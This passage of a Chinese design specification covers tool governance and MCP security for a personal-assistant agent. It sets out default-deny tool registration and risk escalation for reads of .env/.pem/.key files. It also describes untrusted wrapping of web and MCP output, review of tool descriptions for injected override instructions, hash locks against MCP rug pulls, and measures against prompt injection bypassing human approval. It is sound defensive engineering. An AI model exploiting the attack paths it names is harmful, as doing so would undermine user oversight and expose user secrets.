#### 4.1.1 工具瘦身、运行环境隔离与 1A / 1B 分期清单

- **隔离 `agentDir` 并显式关闭 `pi` 旁路扩展与内置工具（零改 `packages/*`）**：
  - 启动 `DefaultResourceLoader` 与 `createAgentSession` 时显式传入助理独立目录 **`agentDir: "%APPDATA%\\pi-assistant\\pi-agent"`**，与原版 `pi` CLI 的 `~/.pi/agent` 彻底隔离（不继承其 `settings.json`、`auth.json`、`extensions/` 与 `packages/`）；
  - 设置 `noExtensions: true`（关闭全局及 `<cwd>/.pi/extensions/` 自动扩展发现，仅通过 `extensionFactories` 代码显式注入助理自身扩展；1C 用户钩子按 §2.2 走独立哈希受控加载）与 **`disabledBuiltinExtensions: ["mcp", "tool-search", "codemode", "llama.cpp"]`**（助理本地模型走 Ollama，同步关闭 `llama.cpp` 内置扩展）；
  - 通过 `createAgentSession` 的 `excludeTools: ["powershell"]` 显式排除 Windows 内置 `powershell` 工具，并在 `tool_call` 守卫对 `powershell` 与任何未登记工具兜底硬拒（防任何配置回灌绕过 Git Bash / 沙箱管线或 `ToolGovernanceRegistry`）。
- **移除 LLM 侧 `request_human_approval` 工具**：降级为 Harness 内部拦截原语 `requestHumanApproval`，不暴露给模型调用。所有层 3 执行授权均由 Harness 在 `tool_call`（及 `runControlledCommand`）拦截点确定性触发并冻结真实参数，彻底消除“参数调包绕过”“双重审批弹窗”与提示注入跳过审批的风险；模型需要向用户提问、澄清需求或征求方案确认时，统一调用 `request_human_input`。
- **补齐受控文件整理工具 `fs_manage`（1A）与 `read` 非文本格式短路指引**：
  - 新增 1A 合并工具 **`fs_manage(action: "move" | "delete", path, newPath?)`**（作用域严格限定非高危 `cwd`，`knowledge/` 笔记仍走 `apply_note_changeset`），将场景 B 高频文件重命名、移动与删除纳入层 1/层 3 管控、`state/backups/` 写前快照、`/undo-edit` 单步可撤销栈与 `FileStateTracker` 同步，避免被迫用不可撤销的 `bash mv/rm`；
  - 助理层对 `read` 做轻量前置格式检测（保持 `read` 纯文本读取职责与 C1 豁免不变）：对 `.pdf`/`.docx`/`.xlsx`/`.pptx` 直接短路拒绝返回原始二进制乱码，给出明确路由指引——位于 `evidence/raw_docs/` 已入库文件引导改用 `search_knowledge`；外部 `cwd` 的 `.pdf` 在 1A 引导经“数据处理 Skill”调用 `scripts/parse_pdf.py` 按页提取（1B 图表/扫描页引导 `analyze_visual`）；外部 Office 文档引导经“数据处理 Skill”在沙箱/受控 Python 读取。
- **合并并后移剪贴板工具**：将原 `clipboard_read` / `clipboard_write` 合并为单工具 `clipboard(action: "read" | "write", text?)` 并移至 **1B**。
- **本地工具全量常驻（保护 DeepSeek Prompt Cache），仅外部 MCP 强制延迟**：1A 本地 19 个工具稳控在 `< 20`（L0）；1B 新增 4 个本地工具后共 23 个本地工具保持全量常驻（不把 1A 工具倒退为延迟加载，避免击穿 DeepSeek 缓存，详见 §4.2.1）；仅在配置了至少 1 个已授权外部 MCP Server 时才条件暴露 `tool_search`：

| 分组 | 1A（核心可用闭环，共 19 个，全量常驻） | 1B（体验增强，+4 个本地常驻共 23 个；配 MCP 时 +1 `tool_search`） |
|---|---|---|
| `pi` 核心工具 | `read`、`grep`、`find`、`ls`、`write`、`edit`、`bash` | — |
| 上下文与状态 | `todo`（内置验收条件与 `verify_cmd`）、`request_human_input`、`search_session_history` | — |
| 知识与记忆 | `search_knowledge`、`memory_search`、`memory_get`、`browse_knowledge_index`、`profile_revoke`、`apply_note_changeset` | — |
| 宿主机受控操作 | `fs_manage`、`host_git`、`open_with_default_app` | `clipboard`（读写合并） |
| 外部调研与视觉 | — | `web_search`、`fetch_url`、`analyze_visual` |
| 外部 MCP 发现（§4.2） | — | `tool_search`（仅已配置外部 MCP 时暴露） |

> 注：1B 后台长命令监控工具 `monitor_shell`（§6）待第 6 章详审后并入 1B 本地常驻清单（届时本地常驻为 24 个）；工具定义总体积不拍脑袋承诺阈值，须在落地前经 `/doctor` 实测校准并精简描述（软预算：1A $\le 3,000$ Tokens，1B 本地 $\le 3,800$ Tokens）。

- **数据处理边界**：CSV/Excel/JSON/PDF 批量清洗与统计不拆分为零散专用工具，统一由 Agent 在 Docker 沙箱（或无 Docker 受控宿主降级态）内编写 Python 脚本执行，配合“数据处理 Skill”。

#### 4.1.2 `request_human_input` 非阻塞执行语义（对齐 §1.4 状态机）

- **工具签名**：`request_human_input(question: string, options?: string[], context?: string)`。
- **复用 `pi` 原生 `terminate: true` 确定性收口（零额外 LLM 轮次）**：工具内部绝不 `await` 挂起等待用户输入；鉴于 `pi` 的 `agent-loop` 在同一批所有工具结果均返回 `terminate: true` 时直接跳过后续 LLM 推理并结束本轮，Harness 在 `executeToolCalls` **之前**派发的 **`message_end`** 事件中预扫描当前 `assistant` 消息的完整 `toolCall` 列表——一旦检出 `request_human_input`，立即将同批其余全部调用（含同批只读调用及第 2 个起重复提问）记入拦截表，随后在 `tool_call` 阶段统一返回 `{ block: true, reason: "已向用户发起提问，本轮终止其余调用", terminate: true }`；`request_human_input` 执行时校验参数，在当前 `runId` 置 `calledAskTool = true` 并写入 Trace，立即同步返回 `{ content, details, terminate: true }`。整批全部携带 `terminate: true`，循环确定性直接结束，无需维护冗余的“同 `runId` 禁续调守卫”；用户下一条消息开启带 `parentRunId` 的新 `runId`（`assistant(tool_call) → tool(tool_result) → user(reply)` 协议兼容性已纳入 §2.1 的 1A DeepSeek 四项必测用例，必要时开启 `compat.requiresAssistantAfterToolResult: true`）。
- **TUI 完整呈现、终态优先级与 Headless 口径**：
  - 因跳过后续 LLM 复述轮次，TUI 对 `request_human_input` 的 `renderResult` **完整清晰地渲染 `context`、`question` 与可选 `options` 列表**；
  - 与 `verify: "human"` 结算优先级：① 存在未完成 `todo` 且 `calledAskTool === true` → `partially_completed (awaiting_user_reply)`；② 无未完成条目但存在 `verify: "human"` 未验证条目 → `partially_completed (awaiting_human_verify)`；③ 无未完成/未验证条目且 `calledAskTool === true` → `completed (asked_user)`；
  - 1C Headless 无人值守模式调用 `request_human_input` 直接 fail-closed 终止，收敛为 `partially_completed (headless_approval_denied)`（非 0 退出码）并在输出中附带提问内容。

#### 4.1.3 零侵入旁路元数据注册表、治理总表与 `/tools` 治理（`TLS-001`、`TLS-007`）

- **旁路注册表 `ToolGovernanceRegistry` 与 Default-Deny 铁律**：在不修改 `packages/*` 源码前提下，使用 TypeBox 强校验注册表按 `toolName` 外挂治理元数据：`{ version, scope, baseRiskLevel: "readonly" | "reversible_write" | "high_impact", idempotencyMode, allowDisable, dependsOn?, sidecarPolicy: "skip" | "conditional" | "always", executionMode: "parallel" | "sequential", headlessPolicy, taintSource, searchKeywords? }`。启动装配时强校验所有内置及自研工具，缺项直接拒绝注册并报 `CONFIG_INVALID`；**Default-Deny 兜底**：任何未在注册表显式登记的未知工具启动期禁止激活，`tool_call` 守卫一律硬拒报 `TOOL_DISABLED`；1B 外部 MCP 工具经 `/mcp add` 登记时默认兜底为 `{ baseRiskLevel: "high_impact", sidecarPolicy: "always", executionMode: "sequential", scope: "external_mcp" }`。
- **静态基准 + 运行期动态风险提级（“只升不降”铁律）**：允许工具声明确定性 `resolveRisk(args, runtimeCtx)`，取 `effectiveRisk = max(baseRiskLevel, resolvedRisk)`，严禁运行期向下豁免降级。
- **全量工具治理属性总表（第 4 章唯一真相源，其余小节引用本表）**：

| 工具名 | 分期 | 风险基准 (`baseRiskLevel`) | 动态提级场景（提至 `high_impact` / 层 3） | 幂等模式 | `sidecarPolicy` | `executionMode` | Headless | 污染源 (`tainted`) | `allowDisable` / 依赖 |
|---|---|---|---|---|---|---|---|---|---|
| `read` | 1A | `readonly` | 读越界普通路径、项目 `.env`/`.pem`/`.key` 等敏感文件（第 4 档） | `none` | `skip` | `parallel` | 允许（越界拒） | 读非受信任 `raw_docs`/`artifacts`/越界读 | `false`（`FileStateTracker` 基石） |
| `grep` | 1A | `readonly` | 起始目录越界（第 4 档） | `none` | `skip` | `parallel` | 允许（越界拒） | 命中非受信任 `raw_docs`/`artifacts`/越界 | `true` |
| `find` | 1A | `readonly` | 起始目录越界（第 4 档） | `none` | `skip` | `parallel` | 允许（越界拒） | 否（仅列路径） | `true` |
| `ls` | 1A | `readonly` | 目标目录越界（第 4 档） | `none` | `skip` | `parallel` | 允许（越界拒） | 否（仅列目录） | `true` |
| `write` | 1A | `reversible_write` | 写 `experience/`、改已有笔记、单轮新建笔记 $> 3$ 篇、`cwd` 写 $> 20\text{MB}$、写自动执行配置（`.gitattributes`/`.gitmodules`/`.vscode/tasks.json`/`.envrc`）、高危 `cwd`/越界 | `state_check` | `skip`（越界 `conditional`） | `sequential` | 仅免审区允许，需审批则拒 | 否 | `true`（`dependsOn: [read]`） |
| `edit` | 1A | `reversible_write` | 同 `write`（修改已有笔记、自动执行配置、`> 20MB` 或越界） | `state_check` | `skip`（越界 `conditional`） | `sequential` | 同 `write` | 否 | `true`（`dependsOn: [read]`） |
| `bash` | 1A | `reversible_write` | 命中高危/LOLBins/未解析路径、沙箱开网、宿主降级（非只读白名单） | `ledger_only` | `always` | `sequential` | Docker 断网允许；宿主降级与需审批均拒 | 沙箱开网/外联拉入数据时置 `true` | `true`（被 `verify_cmd`/数据 Skill 依赖） |
| `todo` | 1A | `reversible_write` | 触发 `verify_cmd` 时经 `runControlledCommand` 走 `bash` 同等提级 | `state_check` | `skip`（`verify_cmd` 走 `always`） | `sequential` | 允许（`verify_cmd` 按 `bash` 口径） | 否 | `false`（状态机核心） |
| `request_human_input` | 1A | `readonly` | 无 | `none` | `skip` | `sequential` | 拒（`headless_approval_denied`） | 否 | `false`（交互协议核心） |
| `search_session_history` | 1A | `readonly` | 无 | `none` | `skip` | `parallel` | 允许 | 否 | `true` |
| `search_knowledge` | 1A | `readonly` | 无 | `none` | `skip` | `parallel` | 允许 | Top-K 实际含非受信任 `raw_doc` 切片时 | `true`（知识库主入口） |
| `memory_search` | 1A | `readonly` | 无 | `none` | `skip` | `parallel` | 允许 | 否 | `true` |
| `memory_get` | 1A | `readonly` | 无 | `none` | `skip` | `parallel` | 允许 | 否 | `true` |
| `browse_knowledge_index` | 1A | `readonly` | 无 | `none` | `skip` | `parallel` | 允许 | 否 | `true` |
| `profile_revoke` | 1A | `reversible_write` | `tainted === true` 或 `untrustedExternalInput === true` | `state_check` | `skip` | `sequential` | 仅干净态允许，`tainted` 拒 | 否 | `true` |
| `apply_note_changeset` | 1A | `high_impact` | 始终走 Changeset 汇总审批面板 | `state_check` | `skip` | `sequential` | 拒（需人工确认） | 否 | `true` |
| `fs_manage` | 1A | `reversible_write` | `action === "delete"`、覆写目标/跨目录 `move`、`> 20MB`、高危 `cwd`、触及自动执行配置 | `state_check` | `skip`（越界 `conditional`） | `sequential` | 需审批则拒 | 否 | `true` |
| `host_git` | 1A | `readonly` | `cwd` 本地写子命令；联网 `fetch`/`pull`/`push`（始终层 3 + 1B 域名/`tainted` 联动） | `ledger_only`（写/联网） | `conditional`（联网子命令） | `sequential` | 仅本地只读允许，写/联网拒 | `fetch`/`pull` 拉入远端内容时 | `true` |
| `open_with_default_app` | 1A | `reversible_write` | `tainted` 态、打开非本会话生成 `.html`/`.htm`/`.svg`/`.md`、或 `raw_docs`/未信任 `cwd` 文件 | `ledger_only` | `skip` | `sequential` | 拒（无 GUI） | 否 | `true` |
| `clipboard` | 1B | `reversible_write` | `action === "read"`（必审）；`tainted` 态下 `action === "write"`（防 Pastejacking） | `ledger_only`（write） | `skip` | `sequential` | 拒 | `action === "read"` 时 | `true` |
| `web_search` | 1B | `readonly` | 命中 §4.4 出站参数异常或 `tainted` 态策略 | `none` | `conditional`（`tainted` 提级） | `parallel` | 干净态允许，命中拦截拒 | 是（始终置 `true`） | `true` |
| `fetch_url` | 1B | `readonly` | 传 `saveTo` 落盘 `raw_docs/inbox/`、命中出站参数异常、`tainted` 态访非白名单域 | `none`（`saveTo` 走 `state_check`） | `conditional`（`tainted` 或 `saveTo`） | `parallel`（`saveTo` 时串行） | 干净态只读允许，需审批/写拒 | 是（始终置 `true`） | `true` |
| `analyze_visual` | 1B | `readonly` | 无（路径越界直接拒） | `none` | `skip` | `parallel` | 允许（受限区） | 分析非 `knowledge/notes/` 与非受信任 `raw_docs` 来源时 | `true` |
| `tool_search` | 1B | `readonly` | 无（仅配置已授权 MCP 时暴露） | `none` | `skip` | `parallel` | 允许 | 否 | `true` |
| `mcp__<server>__<tool>` | 1B | `high_impact`（默认） | 默认必审；命中 §4.4 出站/域名策略（仅全局 `/mcp permissions` 人工降标后按降标执行） | `ledger_only` | `always`（默认） | `sequential` | 默认拒（降标只读且干净态允许） | 是（全局 `trustedReadOnly: true` 除外） | `true`（经 `/mcp` 治理） |

- **单工具停用（`/tools disable|enable`）、依赖提示与分层生效**：
  - 停用清单 `tools.disabled` 持久化于分层配置，**全局与工作区配置取并集（工作区只紧不松）**；
  - **即时生效**：`tool_call` 守卫立即拦截报 `TOOL_DISABLED`，1B `tool_search` 实时从候选池剔除未激活 MCP 工具；
  - **下个会话生效**：当前会话已暴露的 Tool Definitions 静态前缀保持冻结以保护 DeepSeek Prompt Cache，下个会话经 `pi.setActiveTools()` 移除 Schema；
  - 将 `read`、`todo` 与 `request_human_input` 设为 `allowDisable: false`（防误关破坏 `FileStateTracker` 或状态机）；停用被其他能力 `dependsOn` 依赖的工具（如 `bash`、`search_knowledge`）时，TUI 列出受影响功能（如 `verify_cmd`、数据处理 Skill）要求用户确认。
- **被动式健康视图（`/tools [status|info <name>]`）**：无后台轮询，按需汇总启用/暴露态、底层依赖就绪态（Docker/host-fallback、hybrid/fts_only、凭据就绪）、Schema 估算 Token 数及本会话调用/失败计数（复用给 `/doctor`）。

#### 4.1.4 副作用工具幂等与防重入分级（`TLS-009`、`NFR-003`）

- **模型无感原则**：不向 LLM 暴露 `idempotency_key` 参数，全部收口在 Harness 与工具实现层。
- **四级 `idempotencyMode`（精确判据）**：
  - `none`：纯只读工具，跳过账本零写入开销；
  - `state_check`（1A：`write`、`edit`、`apply_note_changeset`、`fs_manage`、`todo`、`profile_revoke`；1B：`fetch_url(saveTo)`）：优先走执行前确定性状态校验（CAS）或主键幂等，同时入账本防重启重放——
    - `write`：常规写先过路径边界与 `FileStateTracker`，磁盘 `sha256 === 待写 sha256` 即幂等短路；人工确认重跑崩溃 `uncertain` 调用时（核对 `(run_id, tool_call_id)` 与 `args_sha256` 一致）**先比磁盘 `sha256 === 待写 sha256`**，命中则短路置 `succeeded` 并刷新 `FileStateTracker`（避免与 §2.1 `FILE_STALE_READ` 死锁）；
    - `edit`：执行前在内存基于原文件内容与替换块计算 **`expected_after_sha256`** 写入账本；崩溃 `uncertain` 重跑时先比磁盘 `sha256 === expected_after_sha256`，命中即判上次已落盘成功并短路刷新 `FileStateTracker`（解决 `old_text` 已被替换导致重放失败的悖论）；
    - `apply_note_changeset` 与 `fs_manage`：按子操作分别校验（`create`/`edit` 比预期内容哈希，`rename`/`move` 检源路径不存在且目标存在且哈希匹配，`delete` 检目标已不存在且备份快照/Git 提交已存在）；
    - `todo`/`profile_revoke`：按主键/目标条目状态幂等；
  - `ledger_only`（1A/1B：`bash`、`host_git` 写/联网子命令、`open_with_default_app`、`clipboard(write)`、外部 MCP）：无法做通用内容 CAS，靠幂等账本拦同一 `tool_call_id` 重放，配合数据处理 Skill 默认覆写独立输出文件及 `host_git` 暂存区预检；
  - `external_key`（二期外部不可逆写）：由 Harness 派生确定性幂等键（`sha256(runId + tool_call_id)`）透传。
- **`tool_idempotency_ledger` 账本与崩溃 `uncertain` 恢复衔接**：落盘于 `state/state.sqlite`（1A 建表记录，1B 跨进程恢复启用），以 `(run_id, tool_call_id)` 为联合唯一键，记录 `tool_name`、`args_sha256`、`expected_after_sha256?`、`status: "in_flight" | "succeeded" | "failed" | "uncertain"` 与 `result_ref`；**`pi` 因 `stopReason === "length"` 自动标失败的截断工具批次不写入账本**。恢复衔接协议（对接 §6 跨进程恢复入口）：`pi` 原生恢复会话不会自动重跑悬空调用；1B 启动恢复入口检测到崩溃 `runId` 残留 `in_flight` 时自动收敛为 `uncertain`（严禁自动重放），在 TUI 展示工具名、参数摘要与建议，由用户显式选择 **`[跳过并写入中断占位符]`** 或 **`[人工确认重跑]`**（选择重跑时由恢复入口按原 `(run_id, tool_call_id)` 与 `args_sha256` 调用对应工具执行器走上述 CAS 短路或重执行，并将结果回填轨迹后继续对话；`succeeded` 直接回放结果、`failed` 允许重试；1C Headless 模式一律报 `IDEMPOTENCY_UNCERTAIN` fail-closed 退出）；随会话删除及留存期策略定期清理。

#### 4.1.5 1B 外部感知工具契约与“参数严格保真”边界

- **`analyze_visual(file_path, question, pages?)`（1B，`MM-004`）**：
  - 仅允许读取 `evidence/artifacts/`、`evidence/raw_docs/`、`knowledge/notes/` 及合法 `cwd`；
  - 量化硬上限（可配，超限前置拒绝报 `MEDIA_LIMIT_EXCEEDED`）：格式经 `pi` `detectSupportedImageMimeTypeFromFile` 魔数校验（`png/jpg/jpeg/webp/gif(首帧)/pdf`）；单图 $\le 10\text{MB}$（上传前复用 `resizeImage` 缩放临时副本不改原图）、PDF $\le 50\text{MB}$、单次 `pages`（支持 `"12"` 或 `"12-14"`）**$\le 3$ 页**（经 §3.5 排除 Windows Store 占位程序的真实 Python 3 + `pymupdf` 渲染）；
  - 精炼文本返回（超限走 C1），不覆盖 `evidence/parsed_cache/`；自动将路径与页码写入分支 `SourceIndex`，计入当前 `runId`（通道 `vision`）与预算；分析非 `knowledge/notes/` 且非 `security.trustedRawDocDirs` 来源时置单轮 `hasExternalSource = true` 与活跃分支 `tainted = true`，结果以 `<external_content source="visual:<path>" untrusted="true">` 包裹。
- **`web_search` 与 `fetch_url`（1B）**：
  - **`web_search(query, options?: { limit?, timeRange?, domains? })`**：可插拔 Provider 接口，**1B 内置国内直连可用默认适配器（博查 Bocha / Tavily 二选一由配置 `search.provider` 选定**，Key 存 DPAPI，遵循代理配置），**未配置 Key 时不暴露给模型**；默认 `limit = 5`（硬上限 `10`），超长走 C1 按条截断；请求前过 §4.4 出站检查，返回后置 `hasExternalSource = true` 与 `tainted = true`；
  - **`fetch_url(url, options?: { extractMode?: "markdown" | "text", saveTo?: string })`**：
    - 仅 GET 与 `http(s)`、最多 5 跳手动重定向、每跳执行 §4.4 域名与 SSRF 校验；
    - **网页文本提取模式（未传 `saveTo`）**：响应体 $\le 5\text{MB}$ 且限文本类 `Content-Type`；按 **HTTP `Content-Type` `charset` → HTML `<meta charset>` → 复用 §3.3 确定性 `UTF-8 (fatal) → GB18030` 解码回退**解决中文 GBK/GB2312 乱码；正文转 Markdown 包裹 `<external_content source="<final_url>" untrusted="true">` 并走 C1；若提取有效正文为空或疑似纯 JS 渲染页（含 `<noscript>` 且有效正文 $< 100$ 字），返回明确标记 `warning: "possible_spa_empty_content"` 防模型盲猜；同会话内对相同规范化 URL 启用轻量内存只读缓存（TTL `10m`，命中不清除 `tainted`）；
    - **受控资料下载模式（传入 `saveTo`）**：为打通“联网调研 → 下载论文 PDF/配图 → 入库检索”闭环，`saveTo` 仅允许相对路径落入 **`evidence/raw_docs/inbox/`**（强路径校验，禁止目录穿越与覆写已有文件，触发层 3 人工确认），允许文本及白名单资料格式（`.pdf`/`.png`/`.jpg`/`.jpeg`/`.webp`，经魔数校验，体积硬上限 $\le 50\text{MB}$，超限报 `MEDIA_LIMIT_EXCEEDED`），落盘后写 `SourceIndex`、置 `tainted = true`，并在持 `writer.lock` 时触发单文件增量入库；
    - 两种模式均将原始 URL 与 `final_url` 写入 `SourceIndex` 并置 `hasExternalSource = true` 与 `tainted = true`；网络/超时异常统一映射为 `NETWORK_ERROR` / `TOOL_TIMEOUT` / `NETWORK_PROXY_ERROR`。
- **“参数严格保真” vs “透明传输层适配”边界**：
  - **严禁篡改语义载荷**：不静默二次转义命令引号/通配符、不私自追加未声明 CLI flag、不静默改写待写文件内容/BOM/换行符、不私自裁剪参数；非法参数直接报错；
  - **允许透明传输层适配（须可追溯）**：Windows ↔ MSYS ↔ Docker 路径卷映射（原始与映射路径同记 Trace）、终端流与网页 UTF-8/GB18030 解码与只读编码检测、视觉临时副本缩放。

### 4.2 外部生态扩展策略与工具延迟加载（`PA-TLS-03`、`SEC-012`）

自定义能力优先封装为本地脚本/CLI + `SKILL.md`；需接入外部工具生态时，基于 `pi` 原生延迟加载与 MCP 扩展能力统一治理。

#### 4.2.1 复用底层原语薄封装、本地全常驻与 DeepSeek Cache 诚实边界

- **复用底层原语与薄自建边界（`packages/*` 零改动）**：因 `pi` 默认 `createMcpExtension` 在 `session_start` 即全量建连、`session_shutdown` 不区分 `reason` 强断、`before_agent_start` 动态改写 `mcp_servers` 且默认 `StdioTransport` 透传 `process.env`，而 `createToolSearchExtension` 不可定制且 `Bm25Ranker` 未从顶层导出，助理采用**关闭 `pi` 默认 `mcp`/`tool-search`/`codemode`/`llama.cpp` 扩展（`disabledBuiltinExtensions`）+ 复用底层工作区包与原生原语薄自建**方案：
  - 引入工作区包 `@earendil-works/pi-mcp` 直接复用 `McpClient`、`StdioTransport({ inheritEnv: false, onStderr })`、`StreamableHttpTransport`、`createMcpToolName` 与 `mcpNamespace`；初始化 `McpClient` 时**明确不声明 `sampling`、`elicitation` 与 `roots` 客户端能力**（防远端 MCP 反向调模型、套取用户输入或探查本机根目录）；
  - 直接复用 `pi` 原生 `pi.registerTool({ ..., exposure: "deferred" })` 与 `pi.setActiveTools()`（自动写入轨迹状态，天然支持 `/tree` 分支与跨进程恢复黏性），不自研 `mcp_call` 代理转发工具；
  - 助理层薄封装 MCP 生命周期管理器与定制 `tool_search` 工具；**1B 仅支持 MCP Tools，明确暂不启用 MCP Resources 三工具（`list_mcp_resources` / `list_mcp_resource_templates` / `read_mcp_resource`）**。
- **DeepSeek Prompt Cache 冲突消解（本地全常驻 + 仅外部 MCP 延迟）**：
  - **实测底座约束**：核实 `packages/ai/src/api/openai-completions.ts` 与 `DEEPSEEK_COMPAT`，`pi` 仅在模型同时具备 `supportsMidConvoSystemMessages && supportsMidConvoToolAdditions` 时才于对话中途就地声明新增工具；**DeepSeek 当前不支持中途追加工具**，调用 `pi.setActiveTools()` 激活延迟工具会将新增定义折叠回顶层 `params.tools`，导致**已累计的 Prompt Cache 前缀整体失效重建**；
  - **应对策略**：
    1. **本地工具全部常驻（`immediate`）**：1A 19 个与 1B 23 个（含第 6 章 `monitor_shell` 为 24 个）本地核心工具始终直接暴露，**绝不把 1A 已有工具在 1B 降级为 `deferred`**；未配置外部 MCP Server 时连 `tool_search` 都不暴露，确保绝大多数日常本地会话做到 **0 次工具列表变更、100% 稳定前缀**；
    2. **外部 MCP 始终强制 `deferred` 并诚实处理重建**：仅在配置了至少 1 个已授权外部 MCP Server 时暴露 `tool_search`；一旦在会话中动态激活新 MCP 工具，TUI 弹出轻量提示「已激活 N 个 MCP 工具，本轮将触发一次 Prompt Cache 重建」，Trace 记录 `cache_rebuild_reason: "tool_activation"`（并在 §7.3 命中率统计中区分“无激活会话”与“含激活会话”）；鼓励单次 `tool_search` 批量激活所需工具降低重建频次；
    3. **L0 / L1 / L2 分级与实测预算**：**L0**（未配置外部 MCP，本地工具全量常驻，`/doctor` 实测校准 Schema 体积，软预算 1A $\le 3,000$、1B 本地 $\le 3,800$ Tokens）→ **L1**（1B 接入外部 MCP 且总工具 $\le 150$，本地常驻 + 外部 MCP 经 `tool_search` 延迟加载）→ **L2**（二期总工具 $> 150$，`bge-m3` + RRF `ToolRanker`，1B 预留接口）。
- **停用/撤销时的 Prompt Cache 保护（三层动作统一）**：执行 `/tools disable` 或 `/mcp revoke` 时——① 立即从 `tool_search` 候选池剔除；② `tool_call` 守卫立即硬阻断（`/mcp revoke` 同步断连/杀进程树）；③ **本会话已暴露 Tool Definitions 静态前缀保持冻结不删改**，下个会话移除 Schema（避免额外缓存击穿）。

#### 4.2.2 `tool_search` 检索交互、中文适配与防呆熔断

- **极简 MCP 能力目录（$\le 300\text{ Tokens}$，`session_start` 冻结，仅在已配置外部 MCP 时注入）**：列出每个已授权 MCP Server 的命名空间与人工审定一句话摘要（不直接透传远端动态 `instructions` 长文本，也不在 `before_agent_start` 动态改写静态前缀），并在目录末提示模型检索英文描述为主的 MCP 工具时优先使用英文或中英双语关键词。
- **L1 轻量中英文 BM25 与人工双语关键词**：在 `apps/personal-assistant` 定制 `tool_search` 内置轻量 BM25 排序器（基于 Node 原生 `Intl.Segmenter('zh-CN')` + 中英文去停用词 + 驼峰/符号拆词 + 精确/前缀高权重）；`/mcp add` / `/mcp refresh` 人工审阅时支持为各 MCP Server/工具补充本地中文 `searchKeywords`（存入快照表，**仅进本地检索索引，绝不注入 LLM Schema**），低于相关性门槛视为未命中。
- **单次激活与会话总量护栏**：`tool_search(query, options?: { namespace?, limit? })` 默认 `limit = 5`（硬上限 `8`），已激活工具标 `already_active` 不占名额；经 `pi.setActiveTools()` 只追加不重排；单会话累计动态激活硬上限 **20 个**（超限报 `TOOL_ACTIVATION_LIMIT` 并提示开新会话）。
- **连续空搜软熔断（默认 2 次）**：按**单次 `runId`** 计数；连续 2 次无新可激活工具时返回可用 MCP 命名空间列表，同 `runId` 第 3 次再搜触发软阻断（暂停本轮 `tool_search` 并引导收敛或提问，**不将任务判为 `failed`**）；成功激活 $\ge 1$ 个新工具或开启新 `runId` 立即清零。

#### 4.2.3 MCP 配置安全边界、真懒连接生命周期与环境隔离

- **配置唯一源与严禁自动加载项目 `.mcp.json`**：所有 MCP Server 定义（含可选 `trustedReadOnly?: boolean` 与工具风险标注覆盖项）仅存于全局配置（`%APPDATA%\pi-assistant\mcp.json` 或全局配置 `mcpServers` 段），不放工作区与 `knowledge/`，且 1C `/evolve` 无权修改。**无论 `cwd` 是否 `/trust`，严禁自动加载项目自带 `.mcp.json` / `.pi/mcp.json`**（检出仅 TUI 提示人工核对后经 `/mcp add` 导入）。
- **真懒连接生命周期与运行时漂移熔断**：
  - 仅在 `/mcp add` / `/mcp refresh <server>` 时通过 `@earendil-works/pi-mcp` 建连拉取工具列表，人工审阅后将元数据快照固化至 `state/state.sqlite`；
  - `session_start` **零连接**，直接从 `state/state.sqlite` 本地快照将各 `mcp__<server>__<tool>` 以 `exposure: "deferred"` 注册至 `pi`，并构建能力目录与 `tool_search` 检索池；
  - 首次实际 `tool_call` 时按需建连（建连超时默认 `10s`，单次调用默认 `30s`；建连失败或 `unhealthy` 报 `MCP_UNAVAILABLE`，调用超时报 `TOOL_TIMEOUT`）；空闲 `15m` 自动优雅关闭；切会话不强杀，仅 `session_shutdown (reason === "quit")`、进程退出或 `/mcp revoke` 时按 **Windows 进程树强杀**（复用 `StdioTransport` 进程树清理，防 `npx`/`uvx` 孙进程残留）；运行中意外退出允许自动重启 1 次，连续崩溃 3 次标 `unhealthy` 暂停拉起；
  - **运行时 `list_changed` 漂移拦截**：已连接期间若收到服务端推送 `notifications/tools/list_changed`，一律视为潜在工具漂移，**立即 fail-closed 断连**并提示用户执行 `/mcp refresh <server>` 重新审阅 Diff 与锁定哈希。
- **最小白名单环境 + 定向 DPAPI 凭据注入**：`StdioTransport` 强制传 **`inheritEnv: false`**（绝不透传宿主机全量 `process.env`），仅注入 Windows 最小基础变量集 + 显式声明的非敏感参数，并叠加 §3.4 provider 环境变量黑名单双重兜底；配置严禁明文密钥（检出报 `CONFIG_INVALID`），统一通过 `credentialRef: "mcp/<server>/<key>"` 由主进程从 DPAPI 缓存**仅定向注入该 Server 自身声明的凭据**。
- **`stdio` 启动与日志隔离**：强制 `shell: false` 参数数组 spawn，隔离 `cwd`，经 `StdioTransport` `onStderr` 回调将 `stderr` 统一写入 `evidence/traces/mcp-<server>.log`（限体积轮转，防污染 TUI）。

#### 4.2.4 供应链安全、防 Rug Pull 哈希锁与 `/mcp` 治理闭环

- **精确版本锁定**：`npx` / `uvx` / `pnpm dlx` 类在线拉取命令**未锁定精确版本号**（或写 `@latest`）默认报 `CONFIG_INVALID` 拒绝启用；远程 HTTP/SSE MCP 仅允许固定 HTTPS 端点；第三方 Skill 人工审阅后手动放入 `knowledge/skills/` 经 Git 版本锁定，禁止静默自动更新。
- **原始 `schema_sha256` 哈希锁（防 Rug Pull）、Schema 兼容规范化与描述投毒审查**：
  - `/mcp add` / `/mcp refresh` 审阅面板完整展示工具描述（超 500 字符或含指令覆盖词高亮告警）并允许补充本地中文 `searchKeywords`；人工确认后**先对远端返回的原始规范化工具清单计算 `schema_sha256`** 存入快照；
  - 随后在注册给 `pi` / DeepSeek 前执行**确定性 `inputSchema` 兼容规范化**（展开简单本地 `$ref`、将 DeepSeek 不支持的 `oneOf`/`anyOf`/`format` 降级为兼容 JSON Schema + 文本说明；若某工具 Schema 无法安全降级则高亮告警，由用户在审阅面板决定跳过/禁用该单工具）；
  - 后续懒连接首次建连 `listTools()` 实时对原始返回重算 `schema_sha256` 比对，**任一漂移立即 fail-closed 断连并报 `SECURITY_BLOCKED`**，要求人工 `/mcp refresh` 核对 Diff。**降标防滥用重置**：凡在 `/mcp refresh` 中检出某工具 `schema_sha256` 发生变更，**自动将该工具此前经 `/mcp permissions` 人工降标的风险标注重置回 `high_impact` + `sidecarPolicy: "always"`**，须重新审阅后方可调整。
- **安全自动挂载与返回值降格**：MCP 工具未降标默认 `high_impact` + `sidecarPolicy: "always"`；所有外部 MCP 返回值（全局配置显式标注 `trustedReadOnly: true` 的本地受信任只读 Server 除外）默认包裹 `<external_content source="mcp:<server>/<tool>" untrusted="true">`、接入 C1 并置 `hasExternalSource = true` 与 `tainted = true`（若返回 `image` 内容块，经 §2.1 `tool_result` 图片守卫落盘至 `evidence/artifacts/<session>/` 防纯文本主模型报错），同时自动接入 §4.3 四层安全与 §4.4 出站检查。
